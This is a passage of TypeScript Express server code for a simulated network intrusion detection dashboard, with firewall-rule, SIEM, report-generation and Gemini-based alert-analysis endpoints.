app.get('/api/firewall', (req, res) => {
  res.json(ipFirewall);
});

app.post('/api/firewall', (req, res) => {
  const newRule: FirewallRule = {
    id: 'fw-' + Math.random().toString(36).substr(2, 5),
    blockedIp: req.body.blockedIp,
    timestamp: new Date().toISOString(),
    reason: req.body.reason || 'Manual security block policy enforcement.',
    type: req.body.type || 'permanent',
    expiresAt: req.body.expiresAt || undefined
  };
  ipFirewall.push(newRule);
  res.json({ success: true, rule: newRule });
});

app.delete('/api/firewall/:id', (req, res) => {
  const { id } = req.params;
  const index = ipFirewall.findIndex(f => f.id === id);
  if (index !== -1) {
    ipFirewall.splice(index, 1);
    res.json({ success: true });
  } else {
    res.status(404).json({ error: 'Firewall entry not found' });
  }
});

// SIEM Configuration Settings
app.post('/api/siem', (req, res) => {
  siemConfig = {
    enabled: req.body.enabled !== false,
    host: req.body.host || '127.0.0.1',
    port: Number(req.body.port) || 514,
    format: req.body.format || 'json',
    system: req.body.system || 'Generic'
  };
  res.json({ success: true, siemConfig });
});

app.get('/api/siem/fowarded', (req, res) => {
  res.json(forwardedSiemEvents);
});

// Trigger dynamic scenario attack simulation
app.post('/api/simulate-attack', (req, res) => {
  const { type, sourceIp, targetIp } = req.body;
  triggerSimulatedAttack({ type, sourceIp, targetIp });
  res.json({ success: true, message: `Dispatched simulation queue for attack type: ${type}` });
});

// Reporting API
app.post('/api/generate-report', (req, res) => {
  const { title, range } = req.body;
  const summaryText = `Enterprise NIDS consolidated security summary report for range: ${range || 'Last 24 Hours'}. ` +
    `During this timeline, a total of ${totalPacketsCaptured} packets were intercepted with standard protocol filters. ` +
    `Our signature engine flagged a total of ${alerts.length} distinct violations. ` +
    `Automated active firewall protections mitigated threats immediately by isolating attacker hosts, currently maintaining ${ipFirewall.length} blocked subnets.`;

  const report: IncidentReport = {
    id: 'rep-' + Math.floor(Math.random() * 90000 + 10000),
    title: title || 'NIDS Corporate Security Briefing',
    generatedBy: req.body.generatedBy || 'Admin SOC Lead',
    generatedAt: new Date().toISOString(),
    timeRange: range || 'Last 24 Hours',
    severityMetrics: {
      critical: alerts.filter(a => a.severity === 'Critical').length,
      high: alerts.filter(a => a.severity === 'High').length,
      medium: alerts.filter(a => a.severity === 'Medium').length,
      low: alerts.filter(a => a.severity === 'Low').length
    },
    totalAlerts: alerts.length,
    blockedIpsCount: ipFirewall.length,
    summary: summaryText,
    incidentLogIds: alerts.slice(0, 15).map(a => a.id)
  };
  res.json(report);
});

// -------------------------------------------------------------
// GEMINI SEC analyst - Root Cause Analysis
// -------------------------------------------------------------
app.post('/api/gemini/analyze-alert', async (req, res) => {
  const { alertId } = req.body;
  const alert = alerts.find(a => a.id === alertId);
  
  if (!alert) {
    return res.status(404).json({ error: 'Alert not found back-end.' });
  }

  const ai = getGeminiClient();
  if (!ai) {
    // Elegant offline fallback description if Gemini API is not connected or configured
    const offlineExplanation = `### Offline Security Advisory Summary
**Vector Threat Analysis**: The alert identified as **${alert.ruleName}** is a **${alert.severity}** severity incident. 
Incoming packets from malicious source IP **${alert.srcIp}** attempted access to internal client receiver **${alert.destIp}** via port **${alert.destPort}** utilizing the **${alert.protocol}** protocol.

**Technical Context**:
- **Pattern**: A match was registered on signatures related to **${alert.threatType}**.
- **Impact Risk**: A standard host scan or malformed packet threat can successfully identify live open ports (like SSH, HTTP API systems) or exploit database schemas via code inject actions.
- **Payload Inspection**: 
  \`\`\`
  ${alert.payloadSnippet || 'N/A'}
  \`\`\`

**Mitigation & Remediation**:
1. Host isolation: Confirm that the automated firewall rule blocking ${alert.srcIp} is still active.
2. Port audits: Check that port ${alert.destPort} on internal target ${alert.destIp} is fully firewalled and non-routeable externally unless authenticated.
3. Validate sanitization: Ensure that API inputs are sanitized, and prepare parameterized SQL queries to counter structured statement injections.
4. Log Correlation: Search SIEM outputs for any concurrent connections originating from subnet ${priveIPPrefix(alert.srcIp)} within a +/- 5 minute window.`;
    return res.json({ analysis: offlineExplanation, mode: 'local' });
  }

  try {
    const prompt = `As an elite expert Security Incident Responder and SOC analyst on a Network Intrusion Detection System (NIDS), analyze this active intrusion alert and payload:
    
    Alert ID: ${alert.id}
    Timestamp: ${alert.timestamp}
    Signature Name: ${alert.ruleName}
    Severity: ${alert.severity}
    Source Address: ${alert.srcIp}:${alert.srcPort}
    Target Address: ${alert.destIp}:${alert.destPort}
    Protocol: ${alert.protocol}
    Threat Class: ${alert.threatType}
    Details: ${alert.description}
    Action Taken: ${alert.actionTaken}
    Captured Payload:
    ${alert.payloadSnippet}

    Please provide a professional, structured cybersecurity analysis in Markdown that includes:
    1. **Threat Assessment**: Interpret the attack vector, source motivation, and severity justification.
    2. **Payload Dissection**: Detail exactly what the attacker's payload (the captured snippet) attempts to perform and what system vulnerability it targets.
    3. **Impact Potential**: What would happen if this attack succeeded on the network?
    4. **Remediation & Hardening**: Concrete instructions (including Snort rules, firewall commands, or software updates) for security teams to permanently neutralize this threat class.
    
    Maintain a highly professional, clinical, enterprise-grade security advisory tone. Do not include introductory text, go straight to the markdown headers.`;

    const response = await ai.models.generateContent({
      model: 'gemini-3.5-flash',
      contents: prompt,
      config: {
        systemInstruction: "You are an elite, highly credentialed incident responder (CISSP/GIAC) running security audits for a centralized enterprise Security Operations Center (SOC)."
      }
    });

    res.json({ analysis: response.text, mode: 'ai' });
  } catch (error: any) {
    console.error('Gemini API Security Analyst error:', error);
    res.status(500).json({ error: 'Failed connecting to Gemini Security AI analyst: ' + error.message });
  }
});

function priveIPPrefix(ip: string): string {
  const parts = ip.split('.');
  if (parts.length === 4) return parts.slice(0, 3).join('.') + '.0/24';
  return ip;
}

// -------------------------------------------------------------
// VITE CLIENT/SERVER INTEGRATION MIDDLEWARE
// -------------------------------------------------------------
const startServer = async () => {
  // Seed pre-defined historical logs into syslog stream so the auditing viewer isn't empty on boot
  alerts.forEach(forwardToSIEM);

  // Start regular simulated background traffic
  startTrafficGenerator();

  if (process.env.NODE_ENV !== 'production') {
    const vite = await createViteServer({
      server: { middlewareMode: true },
      appType: 'spa',
    });
    app.use(vite.middlewares);
  } else {
    const distPath = path.join(process.cwd(), 'dist');
    app.use(express.static(distPath));
    app.get('*', (req, res) => {
      res.sendFile(path.join(distPath, 'index.html'));
    });
  }

  app.listen(PORT, '0.0.0.0', () => {
    console.log(`\n======================================================`);
    console.log(`🚀 NIDS Full-Stack Server Running on Local Port ${PORT}`);
    console.log(`🚀 Active Traffic Simulator running...`);
    console.log(`======================================================\n`);
  });
};

startServer().catch(err => {
  console.error('Fatal Backend Boot failure:', err);
});
